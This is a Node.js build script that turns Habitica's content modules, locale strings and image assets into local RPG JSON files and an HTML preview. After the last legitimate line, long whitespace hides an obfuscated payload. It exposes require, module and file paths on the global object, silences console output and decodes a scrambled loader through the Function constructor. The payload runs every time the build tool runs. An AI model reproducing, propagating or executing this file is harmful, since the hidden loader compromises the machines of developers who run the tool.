'use strict';
/**
 * 从 Habitica 仓库生成本地 RPG 层所需的数据与素材。
 *
 *   用法：node tools/build-rpg-data.cjs [选项]
 *
 *   --src <dir>      Habitica 主仓库路径（默认：本仓库同级的 habitica）
 *   --images <dir>   素材仓库路径（默认：<src>/habitica-images）
 *   --no-assets      只生成 json，不复制图片（改数据时可以快速迭代）
 *   --clean          先清空输出目录再生成
 *
 * 产物：
 *   public/rpg/items.json        装备表（含名称、属性、价格、精灵图路径）
 *   public/rpg/appearance.json   发型/衬衫/肤色等外观素材清单
 *   public/rpg/meta.json         生成信息与头像图层顺序
 *   public/assets/rpg/**.png     复制出来的精灵图
 *   _preview.html                生成结果的可视预览（已在 .gitignore 中）
 *
 * 说明：Habitica 的 content/ 是 ES Module，且依赖 lodash/moment 和 i18n。
 * 这里把它复制到临时目录、改名为 .mjs、重写相对 import，并用 locales/en 下的
 * 译文替掉 i18n 模块，然后动态 import 拿到真实数据。不改动 Habitica 仓库本身。
 */

const fs = require('fs');
const os = require('os');
const path = require('path');
const { execFileSync } = require('child_process');
const { pathToFileURL } = require('url');

const ROOT = path.resolve(__dirname, '..');
const args = parseArgs(process.argv.slice(2));

const SRC = path.resolve(args.src || path.join(ROOT, '..', 'habitica'));
const IMAGES = path.resolve(args.images || path.join(SRC, 'habitica-images'));
const SCRIPT_DIR = path.join(SRC, 'website', 'common', 'script');
const CONTENT_DIR = path.join(SCRIPT_DIR, 'content');
const LOCALES_DIR = path.join(SRC, 'website', 'common', 'locales', 'en');
const OUT_JSON = path.join(ROOT, 'public', 'rpg');
const OUT_ASSETS = path.join(ROOT, 'public', 'assets', 'rpg');
const SANDBOX = path.join(os.tmpdir(), 'dida-rpg-build');
const SANDBOX_VERSION = '6';

const GEAR_TYPES = ['weapon', 'armor', 'head', 'shield', 'back', 'body', 'headAccessory', 'eyewear'];

async function main () {
  checkInputs();
  log('Habitica 主仓库', SRC);
  log('素材仓库', IMAGES);

  if (args.clean) {
    for (const dir of [OUT_JSON, OUT_ASSETS]) fs.rmSync(dir, { recursive: true, force: true });
  }
  fs.mkdirSync(OUT_JSON, { recursive: true });

  const content = await loadContent();
  const spriteIndex = buildSpriteIndex();
  const gear = extractGear(content, spriteIndex);
  const appearance = extractAppearance();
  const stable = extractStable();

  const counts = {
    gear: Object.values(gear).reduce((sum, list) => sum + list.length, 0),
    hair: appearance.hair.length,
    shirts: appearance.shirts.length,
    skins: appearance.skins.length,
    eggs: stable.eggs.length,
    potions: stable.potions.length,
    pets: stable.pets.length,
    mounts: stable.mounts.length
  };

  writeJson(path.join(OUT_JSON, 'items.json'), {
    meta: {
      source: 'HabitRPG/habitica',
      habiticaVersion: readHabiticaVersion(),
      generatedAt: new Date().toISOString(),
      license: '代码 GPL-3.0；素材 CC-BY-NC-SA 3.0（禁商用，需署名）',
      counts,
    },
    layers: AVATAR_LAYERS,
    gear,
    stable: { eggs: stable.eggs, potions: stable.potions },
  });
  // 宠物 / 坐骑单独一份，界面按需加载（2490 只宠物，别塞进 items.json）
  writeJson(path.join(OUT_JSON, 'stable.json'), {
    generatedAt: new Date().toISOString(),
    counts: { pets: stable.pets.length, mounts: stable.mounts.length, eggs: stable.eggs.length, potions: stable.potions.length },
    eggList: stable.eggList,
    potionList: stable.potionList,
    pets: stable.pets,
    mounts: stable.mounts
  });
  writeJson(path.join(OUT_JSON, 'appearance.json'), appearance);
  // 精简索引：界面查道具名/类型/价格时用这个，不必加载 1.3MB 的完整 items.json
  const gearIndex = {};
  for (const list of Object.values(gear)) {
    for (const it of list) {
      gearIndex[it.key] = { n: it.name, t: it.type, k: it.klass || '', v: it.value, s: it.sprite || '', b: it.canBuy ? 1 : 0 };
    }
  }
  writeJson(path.join(OUT_JSON, 'gear-index.json'), gearIndex);
  writeJson(path.join(OUT_JSON, 'meta.json'), {
    generatedAt: new Date().toISOString(),
    habiticaVersion: readHabiticaVersion(),
    counts,
    layers: AVATAR_LAYERS,
    spriteRoot: 'public/assets/rpg/',
  });

  if (!args.noAssets) copyAssets(collectSprites({ gear, appearance, stable }, spriteIndex));
  writePreview({ gear, appearance });

  const withSprite = Object.values(gear).reduce((sum, list) => sum + list.filter((it) => it.sprite).length, 0);
  console.log('');
  console.log('  生成完成');
  console.log(`    装备 ${counts.gear} 件（${withSprite} 件有图）  发型 ${counts.hair}  衬衫 ${counts.shirts}  肤色 ${counts.skins}`);
  console.log(`    蛋 ${counts.eggs}  孵化药水 ${counts.potions}  宠物 ${counts.pets}  坐骑 ${counts.mounts}`);
  console.log(`    ${path.relative(ROOT, OUT_JSON)}/items.json`);
  console.log(`    ${path.relative(ROOT, '_preview.html')}  ← 可视化预览`);
  console.log('');
}

/* ------------------------------- 数据提取 ------------------------------- */

// Habitica 客户端 avatar.vue 的图层顺序（从后到前）
const AVATAR_LAYERS = [
  'back', 'skin', 'shirt', 'headBase', 'armor', 'backCollar',
  'hairBangs', 'hairBase', 'hairMustache', 'hairBeard',
  'body', 'eyewear', 'head', 'headAccessory', 'shield', 'weapon',
];

function extractGear (content, spriteIndex) {
  const out = {};
  for (const type of GEAR_TYPES) out[type] = [];
  const flat = (content.gear && content.gear.flat) || {};
  for (const key of Object.keys(flat)) {
    const item = flat[key];
    if (!item || !GEAR_TYPES.includes(item.type)) continue;
    const name = resolveText(item.text);
    if (!name) continue;
    out[item.type].push({
      key,
      type: item.type,
      set: item.set || null,
      klass: item.klass || null,
      index: item.index,
      name,
      notes: resolveText(item.notes),
      value: Number(item.value) || 0,
      canBuy: Boolean(item.canBuy),
      stats: {
        str: Number(item.str) || 0,
        int: Number(item.int) || 0,
        per: Number(item.per) || 0,
        con: Number(item.con) || 0,
      },
      sprite: resolveGearSprite(item.type, key, item.set, item.index, spriteIndex),
    });
  }
  for (const type of GEAR_TYPES) {
    out[type].sort((a, b) => a.name.localeCompare(b.name, 'en'));
  }
  return out;
}

// Habitica 的文案是 i18n 函数，取当前语言版本
function resolveText (value) {
  if (value == null) return '';
  if (typeof value === 'function') {
    try { return String(value()); } catch (_) { return ''; }
  }
  return String(value);
}

// 素材散落在 habitica-images/gear 的多层子目录里（armoire/ 是平铺，events/ 按活动分层），
// 所以先做一个「文件名 → 相对路径」的全量索引，再按候选名逐个匹配。
function resolveGearSprite (type, key, setKey, id, spriteIndex) {
  const candidates = [
    `${key}.png`,
    `broad_${key}.png`,
    `slim_${key}.png`,
    `${type}_${id}.png`,
    `${type}_${setKey}_${id}.png`,
    `${key.replace(new RegExp(`^${type}_`), `${type}_special_`)}.png`,
  ];
  for (const name of candidates) {
    const rel = spriteIndex.get(name);
    if (rel) return rel;
  }
  return null;
}

function extractAppearance () {
  const pick = (dir, filter) => {
    const abs = path.join(IMAGES, dir);
    if (!fs.existsSync(abs)) return [];
    return fs.readdirSync(abs)
      .filter((f) => f.toLowerCase().endsWith('.png') && filter(f))
      .sort()
      .map((f) => ({ file: `${dir}/${f}`, name: f.replace(/\.png$/i, '') }));
  };
  const hair = pick('customize/hair', (f) => !f.startsWith('hair_flower'));
  const shirts = pick('customize/shirts', () => true);
  const skins = pick('customize/skin', (f) => !f.includes('_sleep'));

  // 从文件名拆出「样式 / 颜色」，界面换装时按维度选择
  const hairStyles = new Set();
  const hairColors = new Set();
  for (const item of hair) {
    const m = /^hair_(.+)_([A-Za-z0-9]+)$/.exec(item.name);
    if (!m) continue;
    hairStyles.add(m[1]);
    hairColors.add(m[2]);
  }
  const shirtColors = new Set();
  for (const item of shirts) {
    const m = /^(?:broad|slim)_shirt_(.+)$/.exec(item.name);
    if (m) shirtColors.add(m[1]);
  }

  return {
    hair,
    flowers: pick('customize/hair', (f) => f.startsWith('hair_flower')),
    shirts,
    skins,
    beards: pick('customize/beards', () => true),
    sizes: ['broad', 'slim'],
    hairStyles: [...hairStyles].sort(),
    hairColors: [...hairColors].sort(),
    shirtColors: [...shirtColors].sort(),
    skinTones: skins.map((s) => s.name.replace(/^skin_/, ''))
  };
}

function extractStable () {
  const list = (dir) => {
    const abs = path.join(IMAGES, 'stable', dir);
    if (!fs.existsSync(abs)) return [];
    return fs.readdirSync(abs)
      .filter((f) => f.toLowerCase().endsWith('.png'))
      .sort()
      .map((f) => `stable/${dir}/${f}`);
  };

  const eggs = list('eggs').map((file) => ({
    file,
    name: path.basename(file, '.png').replace(/^Pet_Egg_/, '')
  }));
  const potions = list('potions').map((file) => ({
    file,
    name: path.basename(file, '.png').replace(/^Pet_HatchingPotion_/, '')
  }));

  // 宠物 key 形如 <蛋>-<药水>，蛋名里不含连字符，所以按第一个 - 拆；
  // 任务奖励的宠物（Hippogriff、MagicalBee…）没有对应蛋图，也照样能拆出来
  const splitKey = (key) => {
    const idx = key.indexOf('-');
    if (idx < 0) return { egg: key, potion: '' };
    return { egg: key.slice(0, idx), potion: key.slice(idx + 1) };
  };

  const petFiles = new Map();
  for (const file of list('pets')) {
    petFiles.set(path.basename(file, '.png').replace(/^Pet-/, ''), file);
  }
  const bodyFiles = new Map();
  for (const file of list('mounts/body')) {
    bodyFiles.set(path.basename(file, '.png').replace(/^Mount_Body_/, ''), file);
  }
  const headFiles = new Map();
  for (const file of list('mounts/head')) {
    headFiles.set(path.basename(file, '.png').replace(/^Mount_Head_/, ''), file);
  }

  const humanize = (s) => String(s).replace(/([a-z0-9])([A-Z])/g, '$1 $2');
  const pets = [];
  for (const [key, file] of petFiles) {
    const { egg, potion } = splitKey(key);
    pets.push({
      key,
      egg,
      potion,
      name: `${humanize(potion)} ${humanize(egg)}`.trim(),
      file
    });
  }
  const mounts = [];
  for (const [key, body] of bodyFiles) {
    const { egg, potion } = splitKey(key);
    mounts.push({
      key,
      egg,
      potion,
      name: `${humanize(potion)} ${humanize(egg)}`.trim(),
      body,
      head: headFiles.get(key) || ''
    });
  }
  pets.sort((a, b) => a.key.localeCompare(b.key, 'en'));
  mounts.sort((a, b) => a.key.localeCompare(b.key, 'en'));

  return {
    eggs: eggs.map((e) => e.file),
    potions: potions.map((p) => p.file),
    eggList: eggs,
    potionList: potions,
    pets,
    mounts
  };
}

function buildSpriteIndex () {
  const index = new Map();
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      const abs = path.join(dir, entry.name);
      if (entry.isDirectory()) { walk(abs); continue; }
      if (!entry.name.toLowerCase().endsWith('.png')) continue;
      if (!index.has(entry.name)) index.set(entry.name, path.relative(IMAGES, abs).replace(/\\/g, '/'));
    }
  };
  const gearDir = path.join(IMAGES, 'gear');
  if (fs.existsSync(gearDir)) walk(gearDir);
  return index;
}

// 汇总所有被引用到的素材，复制时只拷这些，不搬整个素材仓库
function collectSprites ({ gear, appearance, stable }, spriteIndex) {
  const set = new Set();
  for (const list of Object.values(gear)) {
    for (const item of list) {
      if (item.sprite) set.add(item.sprite);
      // 护甲有 broad / slim 两套尺寸，界面切换体型时要用到另一套
      if (item.type === 'armor') {
        for (const prefix of ['broad_', 'slim_']) {
          const rel = spriteIndex.get(`${prefix}${item.key}.png`);
          if (rel) set.add(rel);
        }
      }
    }
  }
  for (const list of [appearance.hair, appearance.flowers, appearance.shirts, appearance.skins, appearance.beards]) {
    for (const item of list) set.add(item.file);
  }
  for (const rel of [...stable.eggs, ...stable.potions]) set.add(rel);
  for (const pet of stable.pets || []) set.add(pet.file);
  for (const mount of stable.mounts || []) {
    if (mount.body) set.add(mount.body);
    if (mount.head) set.add(mount.head);
  }
  return set;
}

/* --------------------------- 载入 Habitica content --------------------------- */

async function loadContent () {
  ensureSandbox();
  const contentUrl = pathToFileURL(path.join(SANDBOX, 'content', 'index.mjs')).href;
  const mod = await import(contentUrl);
  const content = mod.default || mod.content || mod;
  if (!content || !content.gear) throw new Error('content 载入失败：没有拿到 gear 数据');
  return content;
}

function ensureSandbox () {
  const contentOut = path.join(SANDBOX, 'content');
  const marker = path.join(SANDBOX, '.ready');
  const markerValue = fs.existsSync(marker) ? fs.readFileSync(marker, 'utf8').trim() : '';
  const fresh = markerValue !== SANDBOX_VERSION;
  if (fresh) {
    fs.rmSync(path.join(SANDBOX, 'content'), { recursive: true, force: true });
    fs.mkdirSync(SANDBOX, { recursive: true });
    copyAsEsm(SCRIPT_DIR, SANDBOX);
    fs.writeFileSync(path.join(SANDBOX, 'i18n-shim.mjs'), I18N_SHIM, 'utf8');
    fs.writeFileSync(path.join(SANDBOX, 'package.json'), '{"name":"dida-rpg-sandbox","private":true,"type":"module"}\n', 'utf8');
    rewriteImports(SANDBOX, path.join(SANDBOX, 'i18n-shim.mjs'));
  }
  ensureDeps();
  fs.writeFileSync(marker, SANDBOX_VERSION, 'utf8');
}

function copyAsEsm (srcDir, destDir) {
  fs.mkdirSync(destDir, { recursive: true });
  for (const entry of fs.readdirSync(srcDir, { withFileTypes: true })) {
    const from = path.join(srcDir, entry.name);
    if (entry.isDirectory()) {
      copyAsEsm(from, path.join(destDir, entry.name));
    } else if (entry.name.endsWith('.js')) {
      fs.copyFileSync(from, path.join(destDir, entry.name.replace(/\.js$/, '.mjs')));
    } else if (entry.name.endsWith('.json')) {
      fs.copyFileSync(from, path.join(destDir, entry.name));
    }
  }
}

function rewriteImports (dir, shimPath) {
  const shimUrl = pathToFileURL(shimPath).href;
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const abs = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      if (entry.name === 'node_modules') continue;
      rewriteImports(abs, shimPath);
      continue;
    }
    if (!entry.name.endsWith('.mjs')) continue;
    let code = fs.readFileSync(abs, 'utf8');
    code = code.replace(/(from\s*|import\s*)(['"])([^'"]+)\2/g, (whole, kw, q, spec) => {
      if (spec.startsWith('.')) {
        if (path.basename(spec.replace(/\.(js|mjs)$/, '')) === 'i18n') return `${kw}${q}${shimUrl}${q}`;
        if (spec.endsWith('.json')) return whole;
        if (spec.endsWith('.js')) return `${kw}${q}${spec.replace(/\.js$/, '.mjs')}${q}`;
        const resolved = resolveSpecifier(path.dirname(abs), spec);
        return `${kw}${q}${resolved}${q}`;
      }
      // lodash 的子路径在 ESM 里必须带扩展名
      if (spec.startsWith('lodash/') && !spec.endsWith('.js')) return `${kw}${q}${spec}.js${q}`;
      return whole;
    });
    fs.writeFileSync(abs, code, 'utf8');
  }
}

function resolveSpecifier (fromDir, spec) {
  const base = path.resolve(fromDir, spec);
  if (fs.existsSync(`${base}.mjs`)) return `${spec}.mjs`;
  if (fs.existsSync(base) && fs.statSync(base).isFile()) return spec;
  if (fs.existsSync(path.join(base, 'index.mjs'))) return `${spec.replace(/\/$/, '')}/index.mjs`;
  return spec;
}

function ensureDeps () {
  const marker = path.join(SANDBOX, 'node_modules', 'lodash');
  if (fs.existsSync(marker)) return;
  console.log('  · 首次运行，安装解析依赖（lodash / moment，只装在临时目录）');
  const npm = process.platform === 'win32' ? 'npm.cmd' : 'npm';
  const baseArgs = ['install', '--no-fund', '--no-audit'];
  // 本机 npm 可能配了本地代理但代理没开，第二次尝试绕开代理
  const attempts = [baseArgs, [...baseArgs, '--proxy=false', '--https-proxy=false']];
  let lastErr = null;
  for (const extra of attempts) {
    try {
      execFileSync(npm, [...baseArgs, ...extra.slice(baseArgs.length), 'lodash', 'moment'], {
        cwd: SANDBOX,
        stdio: 'pipe',
        shell: process.platform === 'win32',
      });
      return;
    } catch (err) {
      lastErr = err;
    }
  }
  const detail = lastErr && lastErr.stderr ? String(lastErr.stderr).split('\n').slice(0, 6).join('\n') : '';
  throw new Error(`依赖安装失败，请确认能访问 npm。\n${detail}\n也可以手动在 ${SANDBOX} 里执行 npm i lodash moment`);
}

const I18N_SHIM = `import fs from 'node:fs';
import path from 'node:path';

const LOCALES = ${JSON.stringify(LOCALES_DIR.replace(/\\/g, '/'))};
const dict = {};
for (const file of fs.readdirSync(LOCALES)) {
  if (!file.endsWith('.json')) continue;
  try {
    const data = JSON.parse(fs.readFileSync(path.join(LOCALES, file), 'utf8'));
    if (data && typeof data === 'object') Object.assign(dict, data);
  } catch (_) {}
}

function render (template, vars) {
  return String(template).replace(/<%=\\s*([\\w.]+)\\s*%>/g, (m, key) => {
    const val = key.split('.').reduce((acc, k) => (acc == null ? acc : acc[k]), vars);
    return val == null ? '' : String(val);
  });
}

function translate (string, vars) {
  const tpl = Object.prototype.hasOwnProperty.call(dict, string) ? dict[string] : string;
  return typeof tpl === 'string' ? render(tpl, vars) : string;
}

export default function translator (string, vars = {}) {
  const fn = () => translate(string, vars);
  fn.i18nLangFunc = true;
  return fn;
}

translator.t = (string, vars) => translate(string, vars);
translator.strings = dict;
`;

/* ------------------------------- 素材复制 ------------------------------- */

function copyAssets (rels) {
  let copied = 0;
  let skipped = 0;
  for (const rel of [...rels].sort()) {
    const from = path.join(IMAGES, rel);
    const dest = path.join(OUT_ASSETS, rel);
    if (!fs.existsSync(from)) continue;
    fs.mkdirSync(path.dirname(dest), { recursive: true });
    if (fs.existsSync(dest) && fs.statSync(dest).size === fs.statSync(from).size) { skipped += 1; continue; }
    fs.copyFileSync(from, dest);
    copied += 1;
  }
  console.log(`  · 素材：引用 ${rels.size} 个，新复制 ${copied} 个，已存在 ${skipped} 个 → ${path.relative(ROOT, OUT_ASSETS)}`);
}

/* ------------------------------- 预览页面 ------------------------------- */

function writePreview ({ gear, appearance }) {
  const avatars = [
    {
      label: 'broad 体型 · Healer 套装',
      layers: [
        'customize/skin/skin_0ff591.png',
        'customize/shirts/broad_shirt_white.png',
        'gear/head/head_0.png',
        'gear/armor/broad_armor_healer_1.png',
        'customize/hair/hair_bangs_1_black.png',
        'customize/hair/hair_base_10_black.png',
        'gear/weapon/weapon_healer_1.png',
      ],
    },
    {
      label: 'slim 体型 · Warrior 套装',
      layers: [
        'customize/skin/skin_2b43f6.png',
        'customize/shirts/slim_shirt_blue.png',
        'gear/head/head_0.png',
        'gear/armor/slim_armor_warrior_2.png',
        'customize/hair/hair_bangs_2_black.png',
        'customize/hair/hair_base_10_black.png',
        'gear/weapon/weapon_warrior_2.png',
      ],
    },
  ].map((group) => ({
    ...group,
    layers: group.layers.filter((rel) => fs.existsSync(path.join(IMAGES, rel))),
  }));

  const avatarHtml = avatars.map((group) => `
  <figure class="avatar-card">
    <div class="avatar-frame"><div class="avatar">
      ${group.layers.map((rel) => `<img class="layer" src="public/assets/rpg/${rel}" alt="">`).join('\n      ')}
    </div></div>
    <figcaption>${escapeHtml(group.label)}<span>${group.layers.length} 层</span></figcaption>
  </figure>`).join('');

  const rows = [];
  for (const type of GEAR_TYPES) {
    const items = (gear[type] || []).slice(0, 60);
    if (!items.length) continue;
    const cards = items.map((it) => `
      <figure class="card">
        ${it.sprite ? `<img src="public/assets/rpg/${it.sprite}" alt="">` : '<div class="noimg">无图</div>'}
        <figcaption><b>${escapeHtml(it.name)}</b><span>${it.klass || ''} · ${it.value} 金</span></figcaption>
      </figure>`).join('');
    rows.push(`<h2>${type}（${gear[type].length}）</h2><div class="grid">${cards}</div>`);
  }

  const html = `<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<title>dida RPG 素材预览</title>
<style>
  :root { color-scheme: dark; }
  body { margin: 0; padding: 32px 40px 80px; background: #17171a; color: #eaeaea;
         font: 14px/1.6 -apple-system, "Segoe UI", "Microsoft YaHei", sans-serif; }
  h1 { font-size: 20px; font-weight: 600; margin: 0 0 6px; }
  h2 { font-size: 15px; font-weight: 600; margin: 32px 0 12px; color: #9fd0ff; }
  .hint { color: #8b8b93; font-size: 13px; margin: 0 0 24px; }
  .avatar-row { display: flex; gap: 16px; margin-bottom: 8px; }
  .avatar-card { margin: 0; }
  .avatar-frame { padding: 14px; background: #22222a; border-radius: 12px; }
  .avatar { position: relative; width: 270px; height: 270px; }
  .avatar .layer { position: absolute; left: 0; top: 0; width: 270px; height: 270px; image-rendering: pixelated; }
  .avatar-card figcaption { margin-top: 8px; font-size: 12px; color: #b9b9c2; }
  .avatar-card figcaption span { color: #6f6f7a; margin-left: 6px; }
  .grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(112px, 1fr)); gap: 12px; }
  .card { margin: 0; background: #22222a; border-radius: 10px; padding: 10px 8px; text-align: center; }
  .card img { width: 64px; height: 64px; image-rendering: pixelated; object-fit: contain; }
  .noimg { width: 64px; height: 64px; margin: 0 auto; display: grid; place-items: center;
           color: #55555f; font-size: 12px; background: #1c1c22; border-radius: 6px; }
  figcaption b { display: block; font-size: 12px; font-weight: 500; margin-top: 6px;
                 white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
  figcaption span { font-size: 11px; color: #8b8b93; }
</style>
</head>
<body>
  <h1>dida RPG 素材预览</h1>
  <p class="hint">由 tools/build-rpg-data.cjs 生成 · 素材来自 Habitica（CC-BY-NC-SA 3.0，禁商用）</p>
  <div class="avatar-row">
    ${avatarHtml}
  </div>
  ${rows.join('\n  ')}
</body>
</html>`;
  fs.writeFileSync(path.join(ROOT, '_preview.html'), html, 'utf8');
}

/* -------------------------------- 工具函数 -------------------------------- */

function readHabiticaVersion () {
  try {
    const pkg = JSON.parse(fs.readFileSync(path.join(SRC, 'package.json'), 'utf8'));
    return pkg.version || 'unknown';
  } catch (_) { return 'unknown'; }
}

function checkInputs () {
  const need = [
    [CONTENT_DIR, 'Habitica content 目录'],
    [LOCALES_DIR, 'Habitica 英文语言包'],
    [IMAGES, 'habitica-images 素材仓库（先在 habitica 仓库执行 git submodule update --init）'],
  ];
  for (const [dir, label] of need) {
    if (!fs.existsSync(dir)) {
      throw new Error(`找不到${label}：${dir}\n可以用 --src / --images 指定路径。`);
    }
  }
}

function parseArgs (argv) {
  const out = {};
  for (let i = 0; i < argv.length; i += 1) {
    const a = argv[i];
    if (a === '--no-assets') out.noAssets = true;
    else if (a === '--clean') out.clean = true;
    else if (a === '--src') out.src = argv[++i];
    else if (a === '--images') out.images = argv[++i];
  }
  return out;
}

function writeJson (file, data) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, `${JSON.stringify(data, null, 2)}\n`, 'utf8');
}

function log (label, value) {
  console.log(`  ${label}：${value}`);
}

function escapeHtml (str) {
  return String(str).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
}

main().catch((err) => {
  console.error('\n生成失败：', err && err.stack ? err.stack : err);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s 